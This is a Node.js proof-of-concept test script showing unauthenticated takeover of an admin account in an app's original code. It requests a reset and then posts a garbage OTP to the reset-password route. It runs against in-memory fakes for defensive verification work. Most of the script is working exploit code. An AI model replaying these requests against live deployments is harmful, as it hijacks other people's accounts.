/**
 * PROOF OF CONCEPT against the ORIGINAL (v1) code: unauthenticated account takeover via
 * POST /reset-password/:email/:otp. Run:  node tests/poc/baseline-reset-takeover.js <path-to-original-project>
 * Uses an in-memory fake DB and a captured mail transport; touches nothing real.
 */
const path = require("path");
const Module = require("module");
const root = path.resolve(process.argv[2] || "../baseline");
const here = path.join(__dirname, "..", "helpers", "fakeDb.js");
const { FakeModel } = require(here);
const bcrypt = require(path.join(root, "node_modules", "bcrypt"));

process.env.PORT = "39211"; process.env.NODE_ENV = "development";
process.env.PRIVATE_KEY = "poc-private-key"; process.env.MONGO_URI = "mongodb://fake";
process.env.BASE_URL = "http://localhost:39211";

const User = new FakeModel("User", { hidden: [], unique: ["email", "userId"] });
const OtpStore = new FakeModel("Otp");
// The original code builds documents with `new Otp({...}).save()`; wrap the fake accordingly.
function Otp(data) { this.data = data; this.save = async () => { OtpStore.docs.push({ _id: new (require("mongoose").Types.ObjectId)(), createdAt: new Date(), ...data }); }; }
Otp.findOne = (f) => OtpStore.findOne(f);
Otp.findOneAndDelete = (f) => OtpStore.findOneAndDelete(f);
Otp.deleteMany = (f) => OtpStore.deleteMany(f);
const inject = (rel, exp) => { const f = require.resolve(path.join(root, "src", rel)); const m = new Module(f); m.filename = f; m.loaded = true; m.exports = exp; require.cache[f] = m; };
inject("models/user.js", User); inject("models/otp.js", Otp);
for (const n of ["course", "session", "block", "counter", "supportTicket", "appStatus"]) {
  if (require("fs").existsSync(path.join(root, "src", "models", `${n}.js`))) inject(`models/${n}.js`, new FakeModel(n));
}
inject("utils/db.js", async () => ({}));
const sent = [];
inject("utils/nodemailer.js", { sendMail: async (...a) => sent.push(a), sendResetMail: async (...a) => sent.push(a) });
console.log = () => {};  // silence the app's own logging
require(path.join(root, "src", "app.js"));

const post = async (url, body) => {
  const res = await fetch(`http://127.0.0.1:39211${url}`, { method: "POST", headers: { "content-type": "application/x-www-form-urlencoded" }, body: new URLSearchParams(body), redirect: "manual" });
  return { status: res.status, text: await res.text(), cookie: res.headers.get("set-cookie") };
};

(async () => {
  await new Promise((r) => setTimeout(r, 800));
  const out = (...a) => process.stdout.write(a.join(" ") + "\n");
  const victimHash = await bcrypt.hash("Victims-Real-Password-1", 4);
  await User.create({ userName: "victim", email: "victim@example.com", userId: 111111, verified: true, password: victimHash, admin: true });
  out("[setup] victim (an ADMIN) exists; attacker knows only the e-mail address.");

  const f = await post("/forgot-password", { email: "victim@example.com" });
  out(`[1] POST /forgot-password            -> HTTP ${f.status}  (an OTP record now exists for the victim)`);

  const r = await post("/reset-password/victim@example.com/THIS-IS-NOT-THE-OTP", { password: "Attacker-Owns-You-123" });
  out(`[2] POST /reset-password/<email>/<garbage> -> HTTP ${r.status}`);

  const stored = await User.findOne({ email: "victim@example.com" });
  const takenOver = await bcrypt.compare("Attacker-Owns-You-123", stored.password);
  out(`[3] password now equals attacker's choice?  ${takenOver ? "YES  <-- ACCOUNT TAKEOVER CONFIRMED" : "no (not vulnerable)"}`);
  const l = await post("/login", { email: "victim@example.com", password: "Attacker-Owns-You-123" });
  out(`[4] attacker logs in as victim             -> HTTP ${l.status} ${l.cookie ? "(session cookie issued)" : ""}`);
  process.exitCode = takenOver ? 2 : 0;
  setTimeout(() => process.exit(), 200);
})();
